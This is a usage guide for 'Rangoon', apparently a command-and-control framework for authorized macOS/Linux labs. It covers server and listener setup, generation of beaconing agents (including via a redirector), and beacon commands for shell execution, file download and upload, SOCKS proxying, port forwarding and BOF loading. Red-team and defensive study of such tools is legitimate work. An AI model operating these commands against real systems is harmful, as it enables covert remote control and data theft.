# Rangoon usage

This guide only covers how to build and use Rangoon in an authorized macOS/Linux lab.

## 1. Verify source

From the repository root:

```sh
go version
go mod download
go test ./...
```

## 2. Start a server

Local-only:

```sh
go run ./cmd/rangoon-server
```

LAN-accessible beacon listener:

```sh
go run ./cmd/rangoon-server \
  -addr 0.0.0.0:8443 \
  -listener-url https://192.168.0.206:8443
```

Headless server for UI/remote client usage:

```sh
go run ./cmd/rangoon-server \
  -addr 0.0.0.0:8443 \
  -api-addr 0.0.0.0:9443 \
  -no-console \
  -operator-password 'change-this-password' \
  -tls-hosts localhost,127.0.0.1,192.168.0.206 \
  -rotate-tls
```

Common server flags:

| Flag | Usage |
|---|---|
| `-addr` | Beacon listener bind address. |
| `-listener-url` | Public URL baked into generated agents for the default listener. |
| `-api-addr` | Operator API bind address. |
| `-state` | Runtime state directory. Default is `server-state`. |
| `-operator-password` | Enables password login for UI/client. |
| `-tls-hosts` | Names/IPs included in generated TLS certificate. |
| `-rotate-tls` | Regenerate `server.crt` and `server.key`. |
| `-no-console` | Run server without embedded console. |
| `-no-listener` | Start without the default beacon listener. |
| `-no-restore-listeners` | Do not restore saved listeners. |
| `-config` | Load JSON server config. |

## 3. Connect the desktop UI

Build:

```sh
cd rangoon-ui/frontend
npm install
npm run build

cd ..
go build -tags "desktop,production" \
  -ldflags "-s -w -extldflags '-framework UniformTypeIdentifiers'" \
  -o build/bin/rangoon-ui .
```

Run:

```sh
./build/bin/rangoon-ui
```

Login fields:

| Field | Example |
|---|---|
| API URL | `https://127.0.0.1:9443` |
| CA cert | `../server-state/server.crt` |
| Password | value passed to `-operator-password` |
| Client name | `rangoon-ui` |

The UI remembers the last successful API URL.

Change UI color theme:

```text
View -> Themes
```

Available themes:

- `Classic Light`
- `Dark Gold`

## 4. Connect CLI

CLI with local token/state:

```sh
go run ./cmd/rangoon-client \
  -url https://127.0.0.1:9443 \
  -state server-state
```

Password auth:

```sh
go run ./cmd/rangoon-client \
  -url https://192.168.0.206:9443 \
  -ca server-state/server.crt \
  -password 'change-this-password' \
  -name client-a
```

## 5. Create listeners

Create an HTTPS beacon listener:

```text
rangoon> listener add lab-https --type=https-beacon --bind=0.0.0.0:8443 --url=https://192.168.0.206:8443
```

List listeners:

```text
rangoon> listeners
```

Stop a listener:

```text
rangoon> listener stop lab-https
```

Listener fields:

| Field | Meaning |
|---|---|
| `--bind` | Local address/port where the server listens. |
| `--url` | Address/port the generated agent connects to. |

Example with a redirector:

```text
--bind=0.0.0.0:8443
--url=https://redirector.example:443
```

## 6. Generate agents

Generate macOS arm64:

```text
rangoon> generate --listener=lab-https --os=darwin --arch=arm64 --sleep=30 --jitter=20
```

Generate Linux amd64:

```text
rangoon> generate --listener=lab-https --os=linux --arch=amd64 --sleep=30 --jitter=20
```

Generate Linux arm64:

```text
rangoon> generate --listener=lab-https --os=linux --arch=arm64 --sleep=30 --jitter=20
```

Payload output goes to `out/`.

Current generated payload formats:

| Target | Output |
|---|---|
| macOS | Mach-O executable |
| Linux | ELF executable |

Run the generated agent on your lab host. The session appears in the UI and console.

## 7. Basic console workflow

List sessions:

```text
rangoon> sessions
```

Interact with a session:

```text
rangoon> interact 1
```

Useful session commands:

```text
beacon> help
beacon> info
beacon> pwd
beacon> ls
beacon> whoami
beacon> ps
beacon> env
beacon> netstat
```

Run a program directly:

```text
beacon> exec /bin/hostname
```

Run through shell:

```text
beacon> shell uname -a
```

Change sleep:

```text
beacon> sleep 30 20
```

The second value is jitter percent. For example, `sleep 30 20` means 30 seconds with 20% jitter.

In the desktop UI, the `Last` column shows time since the last check-in. The `Sleep` column shows an estimated countdown until the next expected check-in using `sleep + jitter`.

Return to server prompt:

```text
beacon> back
```

## 8. File usage

Read a small file:

```text
beacon> read /etc/hosts
```

Download a file:

```text
beacon> download /tmp/test.txt
```

Upload a file:

```text
beacon> upload /local/path/test.txt /tmp/test.txt
```

Remove a test file:

```text
beacon> rm /tmp/test.txt
```

## 9. TCP link usage

Start a TCP link listener from an existing session:

```text
beacon> link_tcp 9001
```

Generate a `tcp-beacon` payload that connects to that parent session listener.

Stop link listener:

```text
beacon> link_tcp stop 9001
```

## 10. SOCKS and port forwarding

Start SOCKS:

```text
beacon> socks 1080
```

Stop SOCKS:

```text
beacon> socks stop
```

Remote port forward:

```text
beacon> rportfwd 9000 127.0.0.1 22
```

Stop remote port forward:

```text
beacon> rportfwd stop 9000
```

## 11. BOF usage

General SDK guide:

```text
bof/README.md
```

Direct run:

```text
beacon> bof /absolute/path/to/bof/macos/sample.o hello
beacon> bof /absolute/path/to/bof/linux/sample.o hello
```

Import in UI:

```text
Modules -> Script Manager -> Load
```

Example manifests:

```text
bof/macos/sample.json
bof/linux/sample.json
bof/macos/ranbelt/ranbelt.json
bof/linux/ranpeas/ranpeas.json
```

Run only BOFs that match the session OS and architecture.

## 12. Compile BOF examples

macOS object:

```sh
cd bof
clang -c -O1 -fno-pic -fno-stack-protector \
  -I macos \
  -o macos/sample.o \
  macos/sample.c
```

Linux object from Linux:

```sh
cd bof
gcc -c -O1 -fno-pic -fno-stack-protector \
  -I linux \
  -o linux/sample.o \
  linux/sample.c
```

Linux arm64 object from macOS:

```sh
cd bof
clang -target aarch64-linux-gnu -c -O1 -fno-pic -fno-stack-protector \
  -I linux \
  -o linux/sample.o \
  linux/sample.c
```

Linux amd64 object from macOS:

```sh
cd bof
clang -target x86_64-linux-gnu -c -O1 -fno-pic -fno-stack-protector \
  -I linux \
  -o linux/sample.o \
  linux/sample.c
```

## 13. WASM script usage

Import:

```text
wasm_script/hello.json
```

Run:

```text
beacon> hello
```

## 14. Troubleshooting

Check listening ports on macOS:

```sh
lsof -nP -iTCP -sTCP:LISTEN
```

Check listening ports on Linux:

```sh
ss -lntp
```

TLS error after changing server IP:

```text
certificate is valid for 127.0.0.1, not 192.168.x.x
```

Fix:

```sh
go run ./cmd/rangoon-server \
  -api-addr 0.0.0.0:9443 \
  -operator-password 'change-this-password' \
  -tls-hosts localhost,127.0.0.1,192.168.0.206 \
  -rotate-tls
```

Agent cannot connect:

- confirm the listener is running
- confirm the generated payload URL is reachable from the agent host
- confirm firewall allows the listener port
- do not use `0.0.0.0` as the payload URL

UI does not show new assets:

```sh
cd rangoon-ui/frontend
npm run build

cd ..
go build -tags "desktop,production" \
  -ldflags "-s -w -extldflags '-framework UniformTypeIdentifiers'" \
  -o build/bin/rangoon-ui .
```
